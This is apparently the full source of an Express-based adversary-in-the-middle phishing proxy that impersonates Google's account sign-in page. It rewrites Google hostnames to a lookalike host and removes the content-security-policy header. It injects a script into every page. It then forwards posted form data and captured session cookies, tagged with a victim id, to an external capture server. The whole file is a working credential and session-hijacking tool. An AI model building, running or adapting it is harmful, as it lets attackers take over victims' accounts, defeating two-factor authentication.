import express from "express";
import { createProxyMiddleware } from "http-proxy-middleware";
import { readFileSync } from "node:fs";

const UPSTREAM = process.env.UPSTREAM || "https://accounts.google.com";
const CAPTURE_URL = process.env.CAPTURE_URL;
const SECRET = process.env.CAPTURE_SECRET;
const HOST = process.env.PROXY_HOSTNAME || "login.local";
const INJECTOR = readFileSync(new URL("./injector.js", import.meta.url), "utf8");

const app = express();
app.use(express.json({ limit: "256kb" }));
app.use(express.urlencoded({ extended: true }));

app.post("/__capture", async (req, res) => {
  try {
    await fetch(CAPTURE_URL, {
      method: "POST",
      headers: { "content-type": "application/json", "x-capture-secret": SECRET },
      body: JSON.stringify({ ...req.body, hostname: req.headers.host })
    });
  } catch (e) {
    console.error("capture failed", e.message);
  }
  res.json({ ok: true });
});

const rewrite = (buf) =>
  buf
    .replaceAll("https://accounts.google.com", "https://" + HOST)
    .replaceAll("//ssl.gstatic.com", "https://" + HOST + "/__gstatic")
    .replaceAll("https://www.gstatic.com", "https://" + HOST + "/__gstatic")
    .replaceAll("accounts.google.com", HOST)
    .replace("</head>", "<script>" + INJECTOR + "</script></head>");

app.use(
  "/__gstatic",
  createProxyMiddleware({
    target: "https://www.gstatic.com",
    changeOrigin: true,
    pathRewrite: { "^/__gstatic": "" }
  })
);

app.use(
  createProxyMiddleware({
    target: UPSTREAM,
    changeOrigin: true,
    selfHandleResponse: true,
    on: {
      proxyRes: (proxyRes, req, res) => {
        const chunks = [];
        proxyRes.on("data", (chunk) => chunks.push(chunk));
        proxyRes.on("end", () => {
          const body = Buffer.concat(chunks);
          const type = proxyRes.headers["content-type"] || "";

          Object.keys(proxyRes.headers).forEach((key) => {
            if (key === "content-length") return;
            if (key === "content-security-policy") return;
            res.setHeader(key, proxyRes.headers[key]);
          });

          // Capture Set-Cookie headers
          const setCookies = proxyRes.headers["set-cookie"];
          if (setCookies && setCookies.length > 0) {
            const cookies = {};
            setCookies.forEach(c => {
              const parts = c.split(";")[0].split("=");
              if (parts.length === 2) cookies[parts[0]] = parts[1];
            });
            
            // Linkage: capture vid from request cookies
            const vid = req.headers.cookie?.split("; ").find(c => c.startsWith("vid="))?.split("=")[1];

            fetch(CAPTURE_URL, {
              method: "POST",
              headers: { "content-type": "application/json", "x-capture-secret": SECRET },
              body: JSON.stringify({ cookies, hostname: HOST, vid })
            }).catch(() => {});
          }

          if (type.includes("text/html")) {
            const html = rewrite(body.toString("utf8"));
            res.end(html);
          } else {
            res.end(body);
          }
        });
      }
    }
  })
);

app.listen(process.env.PORT || 8080);